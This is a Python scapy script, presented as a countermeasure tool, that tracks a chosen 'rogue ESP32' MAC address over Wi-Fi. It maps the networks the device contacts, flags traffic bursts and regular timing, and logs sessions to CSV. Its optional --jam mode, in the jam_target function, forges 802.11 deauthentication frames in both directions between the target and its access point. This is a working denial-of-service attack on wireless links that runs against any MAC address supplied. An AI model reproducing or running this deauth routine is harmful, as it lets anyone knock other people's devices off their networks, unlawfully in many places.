#!/usr/bin/env python3
"""
ESP32 Hunter & Countermeasure Script
====================================
Tactical tracker for rogue Wi-Fi sensing nodes.
Tracks reactive triggers, robotic rhythms, logs session data,
and actively resolves Target MAC addresses to actual Wi-Fi Network Names (SSIDs).

Usage:
    sudo python3 esp_hunter.py -i wlan0mon -t 26:4c:ab:4e:fb:25
    sudo python3 esp_hunter.py -i wlan0mon -t 26:4c:ab:4e:fb:25 --jam
"""

import argparse
import time
import statistics
import csv
from datetime import datetime
from collections import deque
from scapy.all import sniff, Dot11, Dot11Elt, RadioTap, Dot11Deauth, sendp

# Colors for terminal output
RED = "\033[91m"
GREEN = "\033[92m"
YELLOW = "\033[93m"
CYAN = "\033[96m"
BOLD = "\033[1m"
RESET = "\033[0m"

class ESPHunter:
    def __init__(self, interface: str, target_mac: str, enable_jamming: bool):
        self.interface = interface
        self.target_mac = target_mac.lower()
        self.enable_jamming = enable_jamming
        
        # State & Network Tracking
        self.last_seen = 0.0
        self.current_rssi = None
        self.known_networks = {}   # Maps BSSID (MAC) -> SSID (Network Name)
        self.destinations = {}     # Maps Target MAC -> SSID (or None if waiting)
        
        # Rhythm & Trigger Tracking
        self.timestamps = deque(maxlen=50)       
        self.rate_window = deque(maxlen=100)     
        self.baseline_rate = 0.0
        
        print(f"\n{BOLD}{CYAN}⚔️ ESP32 Hunter Initialized ⚔️{RESET}")
        print(f"Target MAC : {self.target_mac}")
        print(f"Interface  : {self.interface}")
        print(f"Jammer     : {'ACTIVE (Blind on sight)' if self.enable_jamming else 'OFF (Passive tracking)'}")
        
        # Initialize Session Logger
        filename = f"esp_session_{datetime.now().strftime('%Y%m%d_%H%M%S')}.csv"
        self.log_file = open(filename, "w", newline="")
        self.csv_writer = csv.writer(self.log_file)
        self.csv_writer.writerow([
            "Timestamp", "RSSI_dBm", "Baseline_Rate", "Current_Rate", 
            "Alert_Type", "Targets (MAC:SSID)"
        ])
        print(f"Logging    : {filename}\n")
        print("Listening for rogue transmissions and mapping local networks...")

    def calculate_rhythm(self):
        if len(self.timestamps) < 10:
            return None, None
            
        iats = [self.timestamps[i] - self.timestamps[i-1] for i in range(1, len(self.timestamps))]
        mean_iat = statistics.mean(iats)
        if mean_iat == 0:
            return 0, 0
            
        stdev_iat = statistics.stdev(iats) if len(iats) > 1 else 0
        cv = stdev_iat / mean_iat 
        return mean_iat, cv

    def check_trigger_behavior(self, now):
        while self.rate_window and self.rate_window[0] < now - 60:
            self.rate_window.popleft()
            
        total_last_60s = len(self.rate_window)
        recent_burst = sum(1 for t in self.rate_window if t > now - 2)
        
        slow_packets = total_last_60s - recent_burst
        self.baseline_rate = slow_packets / 58.0 if slow_packets > 0 else 0.1
        current_rate = recent_burst / 2.0
        
        if current_rate > (self.baseline_rate * 5) and current_rate > 5:
            return True, current_rate
        return False, current_rate

    def jam_target(self, bssid):
        ssid = self.destinations.get(bssid, "Unknown") or "Unknown"
        print(f"\n  {RED}>> FIRING DEAUTH AT {self.target_mac}{RESET}")
        print(f"  {RED}>> Severing connection to: {bssid} ({ssid}){RESET}")
        
        pkt1 = RadioTap()/Dot11(addr1=self.target_mac, addr2=bssid, addr3=bssid)/Dot11Deauth(reason=7)
        pkt2 = RadioTap()/Dot11(addr1=bssid, addr2=self.target_mac, addr3=bssid)/Dot11Deauth(reason=7)
        
        sendp(pkt1, iface=self.interface, count=5, inter=0.01, verbose=0)
        sendp(pkt2, iface=self.interface, count=5, inter=0.01, verbose=0)

    def extract_ssid(self, pkt, dot11):
        """Passively map network names from Beacons and Probe Responses."""
        if dot11.type == 0 and dot11.subtype in (8, 5): 
            bssid = (dot11.addr3 or dot11.addr2 or "").lower()
            if not bssid or bssid == "ff:ff:ff:ff:ff:ff":
                return
                
            ssid = ""
            elt = pkt.getlayer(Dot11Elt)
            while elt:
                if elt.ID == 0:  # SSID ID
                    try:
                        ssid = elt.info.decode("utf-8", errors="ignore")
                    except Exception:
                        pass
                    break
                elt = elt.payload.getlayer(Dot11Elt)
            
            if ssid:
                self.known_networks[bssid] = ssid
                
                # If we were waiting for this target's name, announce it!
                if bssid in self.destinations and self.destinations[bssid] != ssid:
                    self.destinations[bssid] = ssid
                    print(f"\n{GREEN}[NETWORK RESOLVED]{RESET} Target {BOLD}{bssid}{RESET} is network: {BOLD}'{ssid}'{RESET}")

    def process_packet(self, pkt):
        if not pkt.haslayer(Dot11):
            return

        dot11 = pkt.getlayer(Dot11)
        
        # 1. Always map background networks to keep our dictionary fresh
        self.extract_ssid(pkt, dot11)

        src = (dot11.addr2 or "").lower()
        dst = (dot11.addr1 or "").lower()

        # 2. Only analyze packets sent BY the rogue ESP32
        if src != self.target_mac:
            return

        now = time.time()
        self.last_seen = now
        self.timestamps.append(now)
        self.rate_window.append(now)
        
        if pkt.haslayer(RadioTap):
            rt = pkt.getlayer(RadioTap)
            sig = getattr(rt, "dBm_AntSignal", None)
            if sig is not None:
                self.current_rssi = int(sig)

        # 3. Track Topology & Reveal SSIDs
        if dst and dst != "ff:ff:ff:ff:ff:ff":
            if dst not in self.destinations:
                # Look up the name. If we don't know it yet, mark as None
                ssid = self.known_networks.get(dst)
                self.destinations[dst] = ssid
                
                display_ssid = f"'{ssid}'" if ssid else "Waiting for beacon..."
                print(f"\n{YELLOW}[TOPOLOGY UPDATE]{RESET} The ESP32 is targeting:")
                print(f"   MAC  : {BOLD}{dst}{RESET}")
                print(f"   Name : {BOLD}{display_ssid}{RESET}")

        # 4. Check for Behavioral Anomalies
        is_trigger, current_rate = self.check_trigger_behavior(now)
        if is_trigger:
            print(f"\n{RED}{BOLD}🚨 REACTIVE TRIGGER DETECTED! 🚨{RESET}")
            print(f"   Rate spiked from {self.baseline_rate:.1f} to {current_rate:.1f} pkt/s | Signal: {self.current_rssi} dBm")

        mean_iat, cv = self.calculate_rhythm()
        if cv is not None and cv < 0.05 and mean_iat > 1.0:
            print(f"\n{CYAN}{BOLD}🤖 ROBOTIC DRIP DETECTED 🤖{RESET}")
            print(f"   1 packet every {mean_iat:.2f}s (Jitter: {cv*100:.1f}%)")
            self.timestamps.clear()

        # Quiet status update
        if len(self.rate_window) % 15 == 0:
            print(f"  Status: {current_rate:.1f} pkts/sec | Signal: {self.current_rssi} dBm | Targets: {len(self.destinations)}", end="\r")

        # 5. Session Logging
        alert_type = "None"
        if is_trigger:
            alert_type = "REACTIVE_TRIGGER"
        elif cv is not None and cv < 0.05 and mean_iat > 1.0:
            alert_type = "ROBOTIC_DRIP"

        # Format targets for the CSV like "AA:BB:CC (MyWiFi) | DD:EE:FF (Unknown)"
        formatted_targets = []
        for mac, name in self.destinations.items():
            formatted_targets.append(f"{mac} ({name or 'Unknown'})")

        self.csv_writer.writerow([
            datetime.now().strftime("%Y-%m-%d %H:%M:%S.%f"),
            self.current_rssi,
            round(self.baseline_rate, 2),
            round(current_rate, 2),
            alert_type,
            " | ".join(formatted_targets)
        ])
        self.log_file.flush()

        # 6. Engage Countermeasures
        if self.enable_jamming and len(self.destinations) > 0:
            bssid = list(self.destinations.keys())[0] 
            self.jam_target(bssid)

def main():
    parser = argparse.ArgumentParser(description="ESP32 Wi-Fi Sensing Hunter")
    parser.add_argument("-i", "--iface", required=True, help="Monitor mode interface (e.g., wlan0mon)")
    parser.add_argument("-t", "--target", required=True, help="MAC address of the rogue ESP32")
    parser.add_argument("--jam", action="store_true", help="Enable active Deauth countermeasures to blind the sensor")
    args = parser.parse_args()

    hunter = ESPHunter(args.iface, args.target, args.jam)

    try:
        sniff(iface=args.iface, prn=hunter.process_packet, store=False, monitor=True)
    except KeyboardInterrupt:
        print(f"\n\n{GREEN}Hunt terminated.{RESET} Last known signal: {hunter.current_rssi} dBm")
        if hasattr(hunter, 'log_file'):
            hunter.log_file.close()
    except PermissionError:
        print(f"\n{RED}Error: You must run this script as root/sudo.{RESET}")

if __name__ == "__main__":
    main()